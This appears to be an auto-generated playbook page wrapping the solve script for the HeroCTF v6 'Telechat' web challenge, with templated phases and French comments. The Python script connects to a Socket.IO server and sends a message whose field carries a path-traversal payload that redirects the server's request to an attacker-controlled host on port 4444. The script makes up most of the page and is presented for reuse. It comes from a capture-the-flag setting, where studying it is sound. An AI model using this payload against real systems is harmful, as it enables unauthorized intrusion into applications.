# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1A69AB29A63EDA77`
> Repository: HeroCTF/HeroCTF_v6
> Original path: Web/Telechat/solve/solve.py
> Source: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Web/Telechat/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** HeroCTF V 6
**Difficulty:** 

## Description

Envoyer un message au serveur Connexion au serveur Socket.IO

## Concept

Envoyer un message au serveur Connexion au serveur Socket.IO

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- web_exploitation

## Phases

### analysis: Review the documented script

Envoyer un message au serveur Connexion au serveur Socket.IO

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
import socketio
import argparse

parser = argparse.ArgumentParser(description='Client Socket.IO avec gestion des messages.')
parser.add_argument('--url', type=str, required=True, help='URL du serveur Socket.IO à contacter')
args = parser.parse_args()

sio = socketio.Client()

@sio.event
def connect():
    print("Connexion au serveur réussie!")

@sio.event
def disconnect():
    print("Déconnecté du serveur")

@sio.event
def response(data):
    print(f"Réponse du serveur: {data}")

# Envoyer un message au serveur
def send_msg(report, uuid, message):
    sio.emit('message', {
        'report': report,
        'uuid': uuid,
        'message': message
    })

# Connexion au serveur Socket.IO
if __name__ == '__main__':
    try:
        # Connexion au serveur avec l'URL et un chemin spécifique si fourni
        sio.connect(args.url)
        
        # Simulation d'envoi de message
        send_msg(1, "123e4567-e89b-12d3-a456-426614174000", "123e4567-e89b-12d3-a456-426614174000/../..//{target_ip}:4444/socket.io/?EIO=4&data=a")

        # Rester connecté pour écouter les messages
        sio.wait()

    except Exception as e:
        print(f"Erreur lors de la connexion: {e}")
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `HeroCTF/HeroCTF_v6`
- Path: `Web/Telechat/solve/solve.py`
- Commit: `2908eb81a8677da569a6a6b0007de8afcda3de20`
- URL: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Web/Telechat/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
